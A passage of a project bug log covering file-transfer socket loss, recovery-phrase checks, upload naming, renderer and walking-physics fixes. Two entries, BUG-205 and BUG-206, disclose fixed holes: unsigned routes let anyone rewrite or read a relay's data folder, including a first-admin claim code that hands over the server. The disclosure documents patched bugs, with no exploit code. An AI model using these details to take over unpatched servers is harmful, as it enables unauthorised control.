decides, and `sync_accepts` (`src/gui/pages/files_settings.rs`) acts:
1. the server holds this device's word: settled (a waiting choice counts as saved) and seen;
2. a choice waits (`accept_unsent`): it goes with the whole profile, as before;
3. the server's word differs from the one this device last saw there: another device changed it
   there, so it is taken (never a more open one under the protected setup) and seen;
4. otherwise (never seen there, which includes a server with no profile for the person, whose
   answer is "friends", or the server still holds what was last seen): a device whose person chose
   publishes its choice there (it waits and is confirmed the same way as a choice made now); one
   that never chose takes the server's word.
A choice goes to each server once in a run of the app (`OwnProfile::accept_sent` is per server
now, so switching away and back does not send it again). The choice reaches a server when the app
is on it, not to every background socket at once. Tests: `src/gui/pages/files_settings_tests.rs`
(a device that chose meets a server with no profile; a device that never chose; a word changed
since it was seen; two servers, switching flips nothing; the protected setup) and
`src/net/files_policy_tests.rs` (the rule case by case; an older config loads). One consequence
of the rule as written: a device whose person never chose follows whichever server it is on when
two servers hold different words set elsewhere, so its setting changes as it switches between
them (it has no choice of its own to keep). A config written before this fix reads as not chosen
(no migration, before launch): on such a device the person picks the setting once more (a
different answer, then back) for it to count as theirs.

**Both apps, one more case (2026-10-12).** The word seen is kept per server AND person (the
start of the person's public key: `files_policy::accept_seen_key`, the web's `acceptSeenKey`), so
after a restore from a different recovery phrase on the same device no word counts as seen for the
new person (their servers are new to this device: one that chose publishes its choice there) and the
first person's words stay for a switch back. Before, the old identity's word on a server was taken
for another device's change and turned the setting. Tests: `a_different_person_on_this_device_starts_with_no_word_seen`
and the web's "a different person in this browser", each seen red (desktop: the key without the
person; web: the key stuck on the first person signed in).

**Both apps, a server never seen (the review of 2026-10-12).** A device that chose used to publish
its word on every server it had never seen, which could put a looser word over the person's
newer, tighter one from another device ("anyone" over a phone's "nobody"), and that device then
took it as a change. The relay now says on the person's own copies whether it holds a profile for
them (`stored`, false in the answer to their own request when there is none: its words are
defaults). On a server never seen: no profile there, the device's choice goes (BUG-200's second
sighting still covered); a profile there, the TIGHTER of the two words wins (the device's goes if
tighter, the server's is taken if that is). Safe over convenient: a person who loosened the
setting on one device and then visits a server where another device left it tighter sees it
tighten. Tests: `the_own_copy_says_whether_a_profile_is_stored_here` (relay),
`a_never_seen_server_holding_a_profile_keeps_the_tighter_word` and the `which_word_wins_on_a_server`
table (desktop), the step table and "... the tighter word wins" (web), each seen red.

## BUG-201: a device-to-device file can finish on the receiver while the sender never says "Sent" (FIXED 2026-10-22, found 2026-10-12)

- **Seen:** `engine::file_transfer::tests::one_dial_one_allocation_carries_every_file_with_a_late_candidate`
  failed twice on 2026-10-12 while six worktree builds and a release build loaded the machine
  (src/engine/file_transfer_tests.rs:629, "Sam's side says it went": Rae, the receiver, had both
  files whole and Done, and Sam, the sender, still had the first one short of Done). Each time it
  passed alone in under 2 seconds, and the 60 s loop (`all_done` needs both sides Done) had run
  out, so this is not only slowness: the sender waited a minute for something that never came.
- **Cause (found 2026-10-22, not the one suspected):** the connection's own socket lost datagrams.
  Reproduced with three copies of the test at once beside 16 busy processes (16 of 45 runs failed)
  and logged both sides, every datagram and the test forwarder's own counts: the receiver wrote
  `done` and SCTP sent it again at 1, 2, 4 and 8 seconds; the forwarder received and delivered
  every one to the sender's socket; the sender's loop never read any of them, while answers to
  its own requests did arrive. The receiver closed 15 seconds on (`LINGER`) with `done` never
  acknowledged. Once the forwarder's answers to the Allocate went the same way for 10 seconds,
  and the connection gave up with the server read as not set up. The loop in
  `net/file_link.rs` waited for datagrams with a receive that has a timeout, about fifty times
  a second; on Windows a receive that times out is cancelled, Microsoft documents the socket's
  state as indeterminate after it, and on a loaded machine the datagrams arriving around those
  cancellations were lost. Measured with the diagnosis build: 7 of 9 runs failed with the timed
  receive, 5 of 9 with it and the socket never switched to nonblocking, 0 of 9 with the socket
  nonblocking and the loop sleeping instead.
- **Fixed:** the link's socket is nonblocking for good and the loop sleeps when a turn moved
  nothing (`idle_sleep`: a millisecond at first, at most 20 ms, never past the Rtc's deadline;
  `Link::run`, step 7). `the_loop_sleeps_and_never_receives_with_a_timeout` holds the sleep and
  reads the source so a timed receive put back fails it (seen red). The test forwarder and the
  TURN tests' sockets are nonblocking too. The engine test under load, three copies at once
  beside 16 busy processes: alone, 16 of 45 runs failed before (the first diagnosis build, which
  only printed the links' events) and 0 of 45 after; with the three other flaky tests beside it,
  3 of 60 before and 0 of 60 after. The link's own rule-8 test,
  `a_channel_the_other_side_closes_ends_a_sending_transfer_with_words` (seen failing under load
  on 2026-10-23 by other work), the same way: 7 of 30 loaded runs failed before (the channel never
  opened: the forwarder's answers to the Allocate lost, or the connection's first messages), 0 of
  30 after.
- **Left:** the call manager in `net/webrtc.rs` (voice rooms and calls) waits the same way, a
  receive with a timeout each turn, so on a loaded Windows machine it can lose datagrams too
  (audio, and its data channel's messages). Not changed here: it was not under test, and its
  loop feeds one input per turn by design; the same fix (nonblocking, a short sleep) applies.
  **FIXED 2026-10-24:** both of its sockets are nonblocking for good, and a turn with nothing
  waiting rests for `file_link::idle_sleep` (nothing right after a command, a millisecond after a
  datagram, at most 20 ms, never past the soonest deadline), then advances the peers' clocks as the
  timeout did; still one input per turn. `the_call_loop_sleeps_and_never_receives_with_a_timeout`
  reads the loop's source (seen red against the timed receive); the loopback call tests, which
  run the real loop on real sockets (two apps in one voice room through the forwarder, Opus over
  ICE), pass.
  The rule-9 idea (the sender asking again) stays worth having for a real lost `done`, such as a
  connection that drops between the receiver's check and its `done`.

## BUG-202: one wrong word in a recovery phrase restored a different, empty identity on the desktop (FIXED v0.1505.0, found 2026-10-16)

Found while answering the operator's question about how strong the recovery phrase is. The 24
words carry an 8-bit check worked out from the other 256 bits, so one mistyped or swapped word
almost always (255 times in 256) fails it. The website refused such a phrase; the desktop app
(`src/net/identity.rs` `derive_keypair_from_mnemonic`) fell back to decoding the words with the
check ignored, so a word mistyped as another real word restored a different key: an empty account,
with nothing saying a word was wrong. The fallback's stated reason, that the website might write a
different check, did not hold: it writes the standard BIP39 check, the same as the `bip39` crate.

Fixed: `seed_from_phrase` reads a phrase the way the website does (any case, any spacing) and
refuses it in plain words when the count is wrong, a word is not on the list, or the words do not
add up (`PHRASE_DOES_NOT_ADD_UP`, the same words on the website now, which had said "checksum
failed"). The desktop app's own copy of the word list (`src/net/bip39_wordlist.rs`), used only by
the fallback, was deleted; the website's list is held to the crate's by a pinned SHA-256
(`WORDLIST_SHA256`, checked by `scripts/check-bip39-wordlists.js` in CI) and the official BIP39
test vectors on both apps. Left by design: about 1 wrong word in 256 still passes the 8-bit check
and restores a different, empty identity; that is the BIP39 standard's trade-off and why the restore screens say
to check each word against the written copy.

## BUG-203: a video attached in a public channel showed as a bare path, and its stored name lost its dots (FIXED v0.1509.0, found 2026-10-14)

The operator attached "WH40K Marriah Carey.mp4" in #general with the desktop app's Attach; the chat
showed only "/uploads/1792007203230_WH40KMarriahCareymp4.mp4", and another member said they saw no
video. Three faults, found by a read-only diagnosis on 2026-10-17 (the file itself was served
correctly: 200, video/mp4, 1,121,676 bytes, ranges accepted):

1. Both apps post a public channel's file as nothing but its address. That is by design; the fault
   was in showing it.
2. The desktop app turned only pictures into anything. Every other public file (video, sound, PDF,
   archive, 3D model, HEIC) stayed a bare path, and a relative `/uploads/` path was not even a link,
   while the Attach button's tooltip promised video.
3. The website made a bare `<video preload="none">` with no name, size or Download, which shows
   nothing until pressed, and a video the browser could not decode failed with no word.
4. The relay's `stored_name` filtered the WHOLE name, extension included, keeping only letters,
   digits, `-` and `_`, then added the extension again: `...Careymp4.mp4`. Media uploads had the
   same fault (`resumable.rs` uses it too).

Fixed: both apps draw a card for every file kind a server takes that is not a picture drawn in
place (name without the time prefix, size from a HEAD to the message's own server only, Download,
Show in folder once saved; the website keeps its player and says when the browser cannot play it;
the desktop says a video plays in the computer's own player, because the app's own plays WebM only,
and offers View in 3D for a model). The relay stores `<ms>_<stem>.<ext>` with each run of spaces
and dots in the stem turned into one `_` (`upload_rules::safe_stem`), so the file is now
`<ms>_WH40K_Marriah_Carey.mp4`; no stem holds a space (both apps find links by splitting on
spaces) or a dot. Not fixed by design: the desktop app does not play an MP4 in chat (patents on
the common MP4 formats, docs/reference/media-stance.md); a "Play here" for WebM in chat is a later
step. Tests: `src/gui/pages/chat/public_files_tests.rs` (the page itself, with the member's file
name), `the_stored_name_keeps_its_words_and_its_extension`, the public-file section of
`scripts/tests/private-files-web.test.js`, each seen red.

## BUG-204: without the DXC shader-compiler dlls the game spends minutes compiling its pipelines, then dies of a stack overflow (FIXED v0.1518.0, found 2026-10-18)

A boot check of v0.1517.0 through `just launch-bg` sat with its window "not responding" for about
ten minutes (over 540 s of CPU by the second minute) and then died with only `thread '<unknown>'
has overflowed its stack` on its console: a stack overflow aborts the process, so the panic hook
writes nothing to crash.log and run.log simply stops at the pipeline compile.

Two faults:

1. `just launch-bg` boots `target/release/HumanityOS.exe`, and target/release holds no
   `dxcompiler.dll` + `dxil.dll` once the disk guard or `cargo clean` has emptied it, so the game
   fell back to the old FXC compiler ("DX12 shader compiler: FXC" in run.log). The seven rigs copy
   the pair in through `scripts/lib/dxc-dlls.js`; launch-bg, the boot check CLAUDE.md names for
   every renderer change, did not, so every agent boot check since the folder was last emptied ran
   on FXC. FIXED 2026-10-18 (commit "launch-bg boots on the fast shader compiler"):
   `scripts/dxc-beside-exe.js` puts the pair beside the exe first; the same build then booted with
   "DX12 shader compiler: DXC", pipeline_new 10.7 s, 0 PANIC.
2. The crash itself: FXC cannot compile the cloud march at all. The pipeline-compile threads had
   Rust's 2 MiB default stack, but a bigger stack is NOT the fix: with 64 MiB, and again with
   1 GiB, an FXC boot reached the world at about 186 s and then died about 8.4 minutes into the
   Cloud Transparent compile with `thread 'pso: PBR-lite Cloud Transparent Pipeline' has
   overflowed its stack`, at the same point both times. FIXED v0.1518.0 with the startup work: an
   FXC run builds the other 18 pipelines and leaves the clouds OFF, saying so once in run.log
   (`[Pipelines] clouds are OFF for this run`; `HUMANITY_FXC_CLOUDS=1` tries anyway, a dev
   switch), and every compile thread still gets a 64 MiB stack (`spawn_compile` in
   `src/renderer/pipeline.rs`). Proof: an FXC boot of that build reached the world at 136 s and
   ran 10 minutes with no overflow and no PANIC.

Who it reaches: not the downloads (the Windows release bundles DXC: "Bundled DXC from
.../10.0.26100.0/x64" in the v0.1516.0 build log) and not the operator's taskbar exe (the repo root
holds the pair). Anyone running a bare exe with no dlls beside it, including the raw binary the
in-app updater fetches if it ever lands in a folder without them.

## BUG-205: anyone could rewrite a server's text files under data/ (FIXED v0.1524.0, found 2026-10-20)

`POST /api/files/write` (renamed `/api/data-files/write` the same night, when the Files pages were
merged and the old name was needed for them) took no signature at all: anyone who could reach a
server could overwrite its text files under `data/` (only the text file types the storage layer
allows, within data/, no `..`). It served the old web data-file browser's Save button. Found by
the builder who merged the developer Files page into the Files page and read the route while
renaming it. On the live server since that route was added; the operator was asleep, so it was
fixed the same night rather than waiting.

Fixed: the handler (`src/relay/api.rs` `write_file`) now needs, like the admin stats, a fresh
timestamp (5 minutes), a Dilithium3 signature from the sender's key over
`data_files_write\n{path}\n{BLAKE3 of the content}\n{timestamp}` (`write_purpose`, so a signature
cannot be reused for another file or other content), that timestamp unused by that key
(`auth_nonce_fresh`), and the admin role. The website's HumanityOS folder (`files-folder.js`)
signs through `getPqSignedAuth` and says plainly that only admins can save. Test:
`relay::features::tests::only_an_admin_with_a_signature_may_write_a_data_file`, seen red with the
checks off (the unsigned write answered 200 and really wrote the file). Reading (`/api/data-files`,
`/api/data-files/read`) was left open that night, on the belief that it served only the game data
the website shows. It did not: see BUG-206, which closed it the same day.

## BUG-206: anyone could list and read a server's data/ folder, its first-admin claim code included (FIXED v0.1527.0, 2026-10-20, found 2026-10-20)

`GET /api/data-files` and `GET /api/data-files/read` (`src/relay/api.rs` `list_files`,
`read_file`; `src/relay/storage/data_files.rs`) needed no sign-in and listed and served any text
file under the server's `data/`. That folder is also the running relay's, so it held more than game
data:

- `data/owner-claim-code.txt`, which a fresh server with no admin writes at start (`src/relay/mod.rs`,
  `CLAIM_CODE_FILE`). Its code typed as `/claim <code>` in chat makes that person the server's admin,
  so anyone who found a new server before its owner could have read the code and taken the server.
  The reviewer reproduced reading it on a scratch relay.
- members-only uploads (`data/media-members/`) and uploads waiting to be published
  (`data/media-waiting/`) of a text type (the route reads `.txt`, `.json`, `.csv`, `.md` and the like).

Separately, every deploy copied each `*.json` under the server's `data/` to the public web root
(`scripts/sync-web-root.sh`), so a JSON upload in either folder would have been public there too.

Found 2026-10-20 by the review of that night's merges (v0.1522.0 to v0.1526.0). Checked on the live
server the same day: no claim code file (it has an admin), no `data/media-members/` folder, and
`data/media-waiting/` empty, nor any of them in the web root's copy of `data/`; so nothing was
exposed there. Every self-hosted server that started without an admin was exposed until its owner
claimed it.

Fixed:

1. The deploy publishes only the JSON files git tracks under `data/` (v0.1526.1, commit cd3ba3e72,
   `git ls-files` into rsync; it refuses a folder that is not a git checkout), and
   `scripts/tests/web-root-retired.test.js` holds it to that. A test on the relay's side,
   `relay::storage::files::tests::git_tracks_nothing_in_the_relays_file_folders`, keeps git from
   tracking anything in the relay's file folders (seen red with a scratch file added to
   `data/media-waiting/` in the index).
2. Listing and reading are for this server's admins only, exactly as writing is (BUG-205): both are
   now POSTs with a JSON body carrying the key, the timestamp and a Dilithium3 signature over
   `data_files_list\n{path}` or `data_files_read\n{path}` then `\n{timestamp}` (`list_purpose`,
   `read_purpose`), fresh (5 minutes), used once (`auth_nonce_fresh`), and the admin role
   (`data_files_admin`, which the write uses too). POST, not GET: a key and signature in an address
   is about 10 KB, past nginx's limits. On a fresh server there is no admin, so nobody can read the
   claim code through the server; only the host, from its disk or console, as intended. Test:
   `relay::features::tests::only_an_admin_with_a_signature_may_list_or_read_the_data_folder`
   (unsigned, a signature over another file, the old GETs and a non-admin all refused, the claim
   code never in an answer, an admin lists and reads), seen red with the check answering Ok for the
   list and the read ("no signature, no listing / left: 200 / right: 401").
3. The website's Files page shows the server's data folder only to the server's admins, like its
   Admin place, and signs each request through `getPqSignedAuth` (`web/pages/files-places.js`
   `listed`, `web/pages/files-folder.js` `signedPost`); "How this page works" names it only for an
   admin. Test: `scripts/tests/files-web-places.test.js` 6, seen red with a member's places listing
   it and with the listing back on the unsigned GET.

The comments in `src/relay/storage/files.rs` that said nothing but `/api/files/file/{id}` serves a
members-only file, and that a waiting upload is never at a public address, were false while this
was open; they now name the admin-only data-file routes and the tracked-only deploy.

## BUG-207: at a low frame rate the aboard walk skipped stair treads, and fell off the top of the stairs from the tread below (FIXED 2026-10-20, found 2026-10-20)

Found by `just verify-falls` (scripts/verify-falls.js): walking up the homestead's `stairs-1` (3.0 m,
14 steps up 3.6 m, so 0.214 m risers on 0.257 m treads) and on off the top, a run at about 54 ms
frames dropped 2.79 m instead of 3.00 m, so it landed at 7.39 m/s instead of 7.67. Near a wound
threshold the frame rate could decide which wound you get.

**Cause.** The main loop asked for the floor under the body once a frame, before the walk moved it
(`src/lib.rs`, the room floor raised to the highest stair tread, deck or elevator car within the
0.6 m step up), and the walk (`CameraController::update_first_person`, src/renderer/camera.rs) then
moved the body the whole frame's stride. A stride longer than a tread could land beyond a tread and
never stand on it. Walking off the top, the body fell from the tread below the top whenever a frame
passed over the top tread, which is 0.307 m deep with the 0.05 m a footprint reaches past its end
(`structure::walk_surface`): a frame of 62 ms or more walking, or a sprint (0.51 m a frame at
54 ms). On the way up a long frame skipped interior treads, and at 100 ms frames a sprint (0.95 m a
frame) rose past the 0.6 m step up on every stride, so it could not climb the stairs at all and
walked on through them at floor level.

**Fix.** The floor sampler moved out of the main loop into `src/engine/footing.rs` (`floor_under`,
unchanged), and the main loop now also hands it to the walk (`update_camera_with_floor`). A frame
that would carry the body further than `WALK_SUBSTEP_M` (0.20 m, src/renderer/camera.rs) is walked
as that many shorter steps, each what a frame used to be (move, ladder, jump, gravity, land) on its
share of `dt`, with the floor asked again between them. 0.20 m because it is shorter than the
shallowest tread any structure type has (0.257 m), so no step can pass over a tread, and long
enough that a walk (0.083 m) or a sprint (0.158 m) at 60 frames a second is still one step, so the
walk there is bit for bit what it was; a walk is split only below 25 frames a second, a sprint
below 47.5. The jump, gravity and the falls rules are unchanged. A substep's floor is read where
the wall sweep (which runs after the walk) will hold the body (`footing::floor_along`), so a long
frame walking into a wall does not step onto a deck behind it.

**Cost.** Nothing at normal frame rates (one step, no extra floor sample). Below them, one more
floor sample per extra step. Measured on the shipped ship (7 structure pieces in 5 zones, 148
wall segments) in the test build, where our own code is unoptimised, so an upper bound: 12.1
microseconds a sample, 1.65 of them the floor itself and the rest the wall sweep. A 54 ms walking
frame takes one extra sample (12 microseconds, 0.02% of the frame); the worst, a 100 ms sprinting
frame, takes four, about 0.16 ms (0.16%).

**Tests** (`src/engine/footing.rs`, each seen red first):
- `walking_off_the_top_of_the_stairs_falls_the_same_height_at_any_frame_rate`: at 4 ms frames,
  and from 12 starting points each at 54 ms walking and sprinting and 100 ms walking, the walk off
  the top falls 3.000 m (7.67 m/s). Red before the fix: "at 4 ms frames the walk fell 3.000 m (7.67
  m/s); 10 slow walks did not", each "fell 2.786 m (7.39 m/s)" (5 of the 12 sprints at 54 ms, 5 of
  the 12 walks at 100 ms). Walking at a steady 54 ms was never short off the top: its 0.27 m
  stride cannot pass over the 0.307 m top tread, so the rig's 2.79 m came from a longer frame.
- `walking_up_the_stairs_at_a_low_frame_rate_stands_on_every_tread`: at 54 ms and 100 ms frames,
  walking and sprinting, from 12 starting points each, the body stands on all 14 treads. Red before
  the fix: "43 slow walks up the stairs skipped a tread", among them 7 of the 12 walks at 54 ms
  (one tread each) and every sprint at 100 ms (all 14).
- `at_sixty_frames_a_second_the_walk_is_unchanged`: at 60 frames a second, walking and sprinting
  up and off the stairs, the body is at the same place to the bit every frame as with the walk in
  one step, with the same landing. Red with `WALK_SUBSTEP_M` at 0.1 m (a 60-a-second sprint then
  cut in two): "sprinting at 60 frames a second, frame 13: the substepped walk left the body
  somewhere else; left: Vec3(10.0, 1.7, 4.2166667), right: Vec3(10.0, 1.7, 4.216666)".
- `every_stair_tread_is_deeper_than_a_walk_substep`: holds data/blueprints/structure_types.ron to
  `WALK_SUBSTEP_M`. Red with it at 0.3 m: "the stairs type's treads are 0.257 m deep, shallower
  than a 0.3 m walk substep"; in the same run a 54 ms walk was one step again and the up-the-stairs
  test failed with "7 slow walks up the stairs skipped a tread".
- `a_substep_reads_the_floor_where_the_walls_hold_the_body`: a substep's point past a wall, over a
  deck on the wall's far side, reads the floor on the near side. Red with `floor_along` reading
  the point itself: "a substep through the wall stood the body on the deck behind it; left:
  Some(0.2), right: Some(0.0)".

Not covered here: the running game (`just verify-falls` after the merge).

## BUG-208: walking off an edge left the body "grounded", so Space mid-fall jumped; and walking down the stairs was a 3 m fall (FIXED 2026-10-20, found 2026-10-20)

Found reading the aboard walk for BUG-207 (`CameraController::update_first_person`, now
`walk_step`, src/renderer/camera.rs). Nothing in the walk ever followed the floor DOWN or noticed
it falling away: `is_grounded` was set only by a landing and cleared only by a jump, a ladder,
flight or the planet walk.

1. **Space mid-fall jumped.** Walking off an edge left `is_grounded` set all the way down, so the
   first Space press of the fall launched a full 5 m/s jump in mid-air (once: the jump clears it).
   It never softened a fall, since a landing's speed is taken from the highest point reached, but
   it was a jump from nothing.
2. **Walking down the stairs was a 3 m fall.** A body leaving a tread simply fell, and at the
   walk's 5 m/s the fall's arc (after x metres it has dropped 0.196 x^2 m) stays above the 0.833
   slope of the homestead's stairs for 4.25 m, longer than the whole 3.6 m flight. So
   walking down from the top tread flew clear of every tread and landed at the bottom from 3.0 m:
   7.67 m/s, a sprained ankle in Realistic (from 6.26 m/s; Forgiving reads it at 5.37, under
   that). Sprinting flew on past the stairs' foot.

**Fix.** Each step of the walk now looks at how far the floor under a standing body has dropped.
No deeper than `STEP_DOWN_M` (0.30 m) is a step down: the body follows the floor and stays on its
feet. Deeper is an edge: `is_grounded` is cleared, so Space does nothing until the body lands. That
is how walking down stairs is told apart from walking off an edge: by the size of the drop under
the feet, in a walk whose substeps (BUG-207, 0.20 m, shorter than any tread) cross at most one
riser each, so a stair's drop is always one riser (0.214 m) at any frame rate, and an edge's is the
whole height. 0.30 m because it is deeper than the tallest riser any structure type has and
shallower than the half-metre drop the falls rules count as a (harmless, 3.1 m/s) landing; a 0.2 m
deck edge and an elevator car going down are steps too. Gravity, the jump and the falls rules are
unchanged; a fall off an edge lands exactly as before (`a_landing_is_its_real_speed_at_any_frame_rate`
and the other fall tests are unchanged and pass).

**Tests** (`src/engine/footing.rs`, each seen red first on 6cc5ad8c9, the walk before the fix):
- `space_pressed_in_mid_fall_does_not_jump`: walking on off the top of the 3.0 m stairs, Space
  held from 3 frames into the fall, at 60 frames a second and at 54 ms: the body falls every frame
  and lands from 3.0 m. Red: "at 17 ms frames, Space held from 3 frames into the fall lifted the
  body 0.081 m on frame 0 of the fall".
- `walking_down_the_stairs_is_not_a_fall`: down the stairs from the top tread, walking and
  sprinting, at 60 frames a second and at 54 and 100 ms: the feet are on the floor at the end of
  every frame and nothing lands. Red: "walking at 17 ms: feet up to 0.972 m above the floor, landing
  Some(7.672027)", the same 7.67 m/s landing at 54 and 100 ms, and every sprint up to about 2.2 m
  above the floor.
- `every_stair_riser_is_a_step_down`: every stair type's riser, and a ramp's drop over one walk
  substep, is under `STEP_DOWN_M`. Red with it at 0.2 m: "walking down the stairs type drops 0.214
  m a step, deeper than the walk's 0.2 m step down" (and walking down the stairs fell from the top
  again in that run).

Not covered here: the running game. `just verify-falls` walks up and off the stairs and lets go of
the ladder, both unchanged by this; nothing there walks down the stairs yet.

## BUG-209: a planet fall landed slower than its drop, by an amount the frame rate chose (FIXED 2026-10-20, found 2026-10-20)

**Seen:** `just verify-falls`'s planet legs (Sahara ground, 9.81 m/s^2) measured a 2.62 m drop
landing at 7.03 m/s where the drop gives 7.17: 2% low at 30 frames a second. The ratio, 0.979,
was sqrt(20/21) for 20 frames of 33 ms.

**Why it matters:** the landing speed is what picks the wound (data/medical/falls.ron), so near a
threshold the frame rate decided whether a fall sprained an ankle; at about 54 ms frames the
judge's 3% tolerance would also have gone red.

**Cause:** `surface_walk::vertical_step`'s free fall was semi-implicit Euler: the speed first
(`v -= g dt`), then the height from the new speed (`r += v dt`). That drops the body further than
the speed it has reached, so after N frames the speed is g N dt while the drop is
g dt^2 N(N+1)/2, and the landing (computed by energy from the start of the landing frame,
`falls::landing_speed`) inherited the shortfall: sqrt(N/(N+1)) of the true speed.

**Fix:** the exact parabola over each frame in free fall, height r + v dt - g dt^2 / 2 and speed
v - g dt, entering the terminal-velocity clamp at the moment the speed reaches it (the parabola to
that moment, then steady). Thrust (Space's climb, Shift's powered descent) is unchanged.

**Test:** `surface_move::tests::a_planet_fall_lands_at_its_real_speed_at_any_frame_rate`: a 2.62 m
drop from rest through the whole planet path (`radial_step`, settle glue included) lands at
sqrt(2 g h) within 0.1% at 4, 33 and 100 ms frames. Seen red on the Euler step, already at the
fastest frames: "at 4 ms frames a 2.62 m drop landed at 7.152 m/s, the drop gives 7.170". The
planet walk's 50 tests, the falls tests (21) and the wounds tests (29) pass.

## BUG-210: aboard the home station, Earth and the planets were lit by a Sun turned by the station's attitude (FIXED 2026-10-21, found 2026-10-21)

**Seen:** the first rig capture of the Maps page's world layer (Maps increment 1, vantage
`maps-follow-home`, game clock 20.15 = local noon under the ship): Earth behind the ship was half
lit, its terminator straight through the middle, when the Sun stood directly above the ship and
the whole day side should have faced it.

**Why it matters:** every view of Earth or a planet from aboard the home (the deck, the windows,
the hi-res screenshot, the camera screens' sky, now the Maps page) showed day and night in the
wrong place, by the station's attitude: with the LVLH attitude that turns once a day, the error
swept round the whole planet over a game day. The god rays aimed at the same wrong Sun.

**Cause:** aboard, the render frame is the hull's body frame (v0.1225): every body is placed and
turned by `station::to_hull` (lib.rs, "HULL FRAME, site 1 of 3") and the scene's sun light is
turned too (site 2). The direction handed to the CELESTIAL pass and the god rays,
`sun_dir_f = (sun_world_pos - ship_world_pos).normalize()`, was never turned: world axes against
hull-frame geometry. At local noon the world-axes Sun is horizontal (the orbit lies in the
equatorial plane), so read as a hull-frame vector it sat on the ship's horizon. It predates the
hull frame (v0.451's "light the bodies by the real Sun"), and the hull-frame change listed three
sites and missed this fourth. Off the station `to_hull` is the identity, which is why every
planet-surface and dev-travel vantage was right.

**Fix:** one function, `engine::ipc::celestial_sun_dir` (`celestial_sun_dir_from` in pure form),
turns the direction into the render frame; the live frame (lib.rs) and every off-screen view
(`render_view_onto`) call it.

**Test:** `engine::ipc::celestial_sun_tests::aboard_the_celestial_sun_is_in_the_hull_frame`: aboard
at local noon at three times of day the celestial Sun is the hull's up within 0.001; off the
station it keeps the world's axes. The red message is in the test's comment. The rig's
`maps-follow-home` and `maps-follow-home-later` captures show the result.

**Lanes:** the renderer's lighting lane (2026-10-21) owns `renderer/light.rs` and the room GI, not
this call; the change is the direction's frame at the two call sites, nothing in the renderer.

## BUG-211: from the ship, Earth showed its north pole where its equator should face (FIXED 2026-10-21, found 2026-10-21)

**Seen:** Maps increment 1's builder, in its map view and in the live game: from the UHS
Mothership, in a synchronous equatorial orbit over -122.3 (`data/stations/home.ron`), the Earth
behind and below the ship showed the Arctic ice cap, Greenland, Canada and Siberia round it, where
the Pacific on the equator at 122 W belongs.

**Cause:** aboard, the render frame is the hull's body frame (v0.1225). Every body's POSITION went
through it (`station::to_hull`, lib.rs "HULL FRAME, site 1") and so did `rot_d`, the f64 rotation
the frame places terrain points with (`planet_build::body_render_rot`). But the ORIENTATION every
draw of a body carries, the f32 `rotation` in the celestial loop, stayed
`Quat::from_rotation_y(spin)`: the spin alone. The uniform sphere, the patches, the cloud deck and
the atmosphere dome, the trees, OSM buildings and water on a planet were all turned by it, and the
type-12 shader reads a fragment's latitude and longitude through the inverse model matrix
(`inv(model) * (fragment - centre)`). So aboard, Earth's +Y, its north pole, was drawn along the
hull's +Y, which under LVLH is straight up through the floor at the ship. Off the station the hull
frame is the identity, which is why every planet-surface and dev-travel view was right. It
predates BUG-140 and BUG-210.

**Fix:** `planet_build::body_model_rot` is `body_render_rot` narrowed to f32, and the celestial
loop's `rotation` comes from it (lib.rs, beside `spin_f64`), so the draws' orientation and the
placement are the same formula. The cloud deck's reprojection used the spin alone too
(`frame_shells`, the planet-local camera and the resolve's content rotation `M`): it now takes the
view's f64 rotation (`ShellView::rot64`), and `M = R_prev * R_now^-1` from the previous frame's
whole rotation (`EngineState::cloud_prev_rot`, was `cloud_prev_spin`), which off the station is
the old `Ry(-(spin - prev))` exactly, and aboard the synchronous station is nearly the identity
(the hull's turn cancels the spin in the render frame) instead of a spurious spin.

**Also on the way, the same miss: the orbit rings aboard.** The planets' and the Moon's orbit
lines were drawn in the world's axes while their bodies went through the hull frame, so aboard a
ring missed its own body and lay across the sky (lib.rs, the orbit paths' `world` closure). They
now go through `station::to_hull` like the bodies.

**Test:** `engine::planet_build::body_rot_tests::from_the_ship_earth_shows_its_equator_under_the_ship_and_its_pole_to_the_north`,
through the engine's own chain (the orbit re-phased by the sun's azimuth, the LVLH attitude, the
spin from the clock, Earth's centre by `to_hull`, the draws' rotation, the shader's lat/lon) at
four dates and five hours: the point under the ship at latitude 0, longitude -122.3, and Earth's
pole along the world's north in the hull's axes. Seen red on the spin-only rotation: "sun azimuth
0, hour 0: the point under the ship is drawn at latitude 90.000, longitude -18.435, not on the
equator at -122.3".

**Seen in the running game, 2026-10-21 about 17:30 and 18:20 UTC** (probe rig, `maps-follow-home`;
the before is the main checkout's build of 9783d012b, which differed from the fixed tree only in
the fix's files): before, the Arctic ice cap fills the middle of Earth's disc under the ship;
after, the open Pacific with the noon sun glint, Mexico and Baja California at one side of the
disc and Colombia and Ecuador further round, as the equator at 122 W should look. The planets'
rings now run parallel to the ship's own orbit line (no axial tilt in the game, so the ecliptic
is the equator's plane); before, one crossed it. `home-clock-noon` shows the rings through the
zenith along the orbit, where they were across the horizon.

## BUG-212: from the ground at night the Moon was drawn black (FIXED 2026-10-21, found 2026-10-21)

**Seen:** BUG-140's rig frame over Silverdale at night had the Moon exactly where the model put
it, but black, visible only by the orbit lines it hid (see BUG-140, "Also found on the way").

**Cause:** the celestial pass has one sun, and it is the sun AT THE CAMERA. lib.rs multiplies its
colour by the air's transmittance toward the Sun from the camera (`sun_transmittance`, v0.915 and
v0.1004) and the pass scales its strength by the camera's day factor (`celestial_sun_day`, BUG-057
#1). After sunset both are zero, which is right for the ground and the near scene and wrong for a
body in the sky, which the Sun lights whatever time it is where the camera stands. On top of
that, the near scene's aerial haze (`aerial_apply`) was applied to the Moon as if it stood in the
air: the haze alone left 0.42 of it 40 degrees up at sea level, while the atmosphere dome drawn
over it already dims it by the extinction on its own line of sight.

**Fix:** a body that is not the frame body (the one the camera stands on or flies over) carries
its own sunlight in its material's `params2`: the Sun before any air at the celestial pass's full
strength (`key_lights::SUN_RGB`, `CELESTIAL_SUN_I`), coloured by the air on the camera's line of
sight TO THAT BODY (`atmosphere::sun_transmittance` at its own elevation), only the colour, since
the dome's grey alpha on that line supplies the brightness (`renderer::key_lights::sky_body_sun`,
`sky_body_params`; lib.rs collects every body surface drawn, `BodyDraw`, and writes them after the
sun's tint). A material the frame body uses keeps zeros, the camera's sun. The shader's
`body_sun()` and `is_sky_body()` (80-fragment-shared.wgsl, Rust twin `celestial_sun_for`) light
the shared tail, the sea's `water_shade` and the type-12 ocean glint with it, and a sky body skips
`aerial_apply`. The cloud deck (type 15) uses `params2` for its slab and is never a sky body.

**Tests** (each seen red, the red message in its doc comment):
`renderer::key_lights::sky_body_tests::from_the_ground_at_night_the_moon_is_lit_by_the_sun_and_the_ground_is_not`
